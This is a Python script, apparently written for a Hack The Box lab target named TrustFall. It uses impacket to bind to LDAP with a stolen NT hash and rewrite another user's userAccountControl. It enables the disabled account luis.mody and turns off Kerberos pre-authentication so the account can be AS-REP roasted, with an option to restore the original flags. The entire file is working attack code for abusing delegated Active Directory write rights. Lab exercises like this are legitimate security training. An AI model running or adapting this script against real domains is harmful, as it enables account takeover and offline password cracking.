#!/usr/bin/env python3
"""AraizCorp TrustFall UAC helper for the david.m -> luis.mody transition."""

import argparse
import sys

from impacket.ldap import ldap, ldapasn1

UF_ACCOUNTDISABLE = 0x0002
UF_DONT_REQ_PREAUTH = 0x400000
DEFAULT_LM = "aad3b435b51404eeaad3b435b51404ee"

BANNER = r"""
    ___                 _         ____
   /   |  ___________  (_)___   / ____/___  ________
  / /| | / ___/ ___/ / / / __ \/ /   / __ \/ ___/ _ \
 / ___ |/ /  / /__/ /_/ / /_/ / /___/ /_/ / /  /  __/
/_/  |_/_/   \___/\__/_/\____/\____/\____/_/   \___/

        AraizCorp - Pentest Division
        Target: TrustFall (HTB)
        Module: UAC Write (david.m -> luis.mody)
"""


def split_hash(value):
    if ":" in value:
        lm_hash, nt_hash = value.split(":", 1)
        return lm_hash or DEFAULT_LM, nt_hash
    return DEFAULT_LM, value


def describe(value):
    flags = []
    if value & UF_ACCOUNTDISABLE:
        flags.append("ACCOUNTDISABLE")
    if value & UF_DONT_REQ_PREAUTH:
        flags.append("DONT_REQ_PREAUTH")
    return ", ".join(flags) or "neither target flag"


def lookup(connection, base_dn, account):
    results = connection.search(
        searchBase=base_dn,
        searchFilter=f"(&(objectCategory=person)(sAMAccountName={account}))",
        attributes=["distinguishedName", "userAccountControl"],
    )
    for result in results:
        if not isinstance(result, ldapasn1.SearchResultEntry):
            continue
        values = {}
        for attribute in result["attributes"]:
            values[str(attribute["type"])] = str(attribute["vals"][0])
        if "distinguishedName" in values and "userAccountControl" in values:
            return values["distinguishedName"], int(values["userAccountControl"])
    raise RuntimeError(f"account not found: {account}")


def desired_value(current, action):
    if action == "apply":
        return (current & ~UF_ACCOUNTDISABLE) | UF_DONT_REQ_PREAUTH
    if action == "restore":
        return (current | UF_ACCOUNTDISABLE) & ~UF_DONT_REQ_PREAUTH
    return current


def parse_args():
    parser = argparse.ArgumentParser(
        description="Read or change luis.mody userAccountControl using david.m's delegated write."
    )
    parser.add_argument("action", choices=("status", "apply", "restore"))
    parser.add_argument("--hash", required=True,
                        help="NT hash or LM:NT hash for the authenticating user")
    parser.add_argument("--user", default="david.m")
    parser.add_argument("--target", default="luis.mody")
    parser.add_argument("--domain", default="trustfall.htb")
    parser.add_argument("--dc-ip", default="192.168.1.32")
    parser.add_argument("--ldap-host", default="dc01.trustfall.htb")
    parser.add_argument("--base-dn", default="DC=trustfall,DC=htb")
    return parser.parse_args()


def main():
    print(BANNER)
    args = parse_args()
    lm_hash, nt_hash = split_hash(args.hash)
    connection = ldap.LDAPConnection(
        f"ldap://{args.ldap_host}", args.base_dn, args.dc_ip
    )
    connection.login(args.user, "", args.domain, lm_hash, nt_hash)
    print(f"[*] LDAP bind: {args.domain}/{args.user}")

    dn, current = lookup(connection, args.base_dn, args.target)
    print(f"[*] Target: {dn}")
    print(f"[*] Current UAC: {current} ({describe(current)})")

    wanted = desired_value(current, args.action)
    if wanted != current:
        print(f"[*] Writing UAC: {wanted} ({describe(wanted)})")
        connection.modify(
            dn,
            {"userAccountControl": [(ldap.MODIFY_REPLACE, [str(wanted).encode()])]},
        )

    _, verified = lookup(connection, args.base_dn, args.target)
    print(f"[+] Verified UAC: {verified} ({describe(verified)})")
    if verified != wanted:
        print("[-] Verification mismatch: the directory did not retain the requested value")
        return 1
    return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except Exception as exc:
        print(f"[-] {exc}", file=sys.stderr)
        sys.exit(1)